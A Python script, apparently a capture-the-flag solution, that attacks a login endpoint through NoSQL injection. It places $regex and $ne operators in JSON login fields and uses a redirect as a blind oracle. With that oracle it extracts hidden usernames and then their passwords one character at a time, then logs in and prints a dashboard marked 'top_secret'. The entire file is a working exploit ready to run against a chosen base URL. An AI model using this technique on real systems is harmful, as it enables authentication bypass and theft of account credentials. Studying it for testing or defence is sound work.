import re
import string
import sys

import requests


BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost:8080"
SESSION = requests.Session()
USERNAME_CHARSET = string.ascii_lowercase + string.digits
PASSWORD_CHARSET = string.ascii_letters + string.digits


def matches(payload):
    response = SESSION.post(
        f"{BASE}/login", json=payload, allow_redirects=False, timeout=5
    )
    return response.status_code == 302 and response.headers.get("Location") == "/whoareyou"


def enumerate_username(excluded):
    known = ""
    while True:
        for character in USERNAME_CHARSET:
            prefix = re.escape(known + character)
            excluded_pattern = "|".join(re.escape(name) for name in excluded)
            username_pattern = f"^(?!(?:{excluded_pattern})$){prefix}.*"
            payload = {
                "username": {"$regex": username_pattern},
                "password": {"$ne": None},
            }
            if matches(payload):
                known += character
                print(f"username: {known}")
                break
        else:
            return known or None


def enumerate_password(username):
    known = ""
    while True:
        for character in PASSWORD_CHARSET:
            prefix = re.escape(known + character)
            payload = {
                "username": username,
                "password": {"$regex": f"^{prefix}.*"},
            }
            if matches(payload):
                known += character
                print(f"password for {username}: {known}")
                break
        else:
            return known or None


excluded = []
while True:
    username = enumerate_username(excluded)
    if username is None:
        raise SystemExit("no hidden account found")
    excluded.append(username)

    password = enumerate_password(username)
    if password is None:
        continue

    response = SESSION.post(
        f"{BASE}/login",
        json={"username": username, "password": password},
        allow_redirects=False,
        timeout=5,
    )
    if response.status_code != 302 or response.headers.get("Location") != "/dashboard":
        continue

    dashboard = SESSION.get(f"{BASE}/dashboard", timeout=5).text
    if "top_secret" in dashboard:
        print(dashboard)
        break
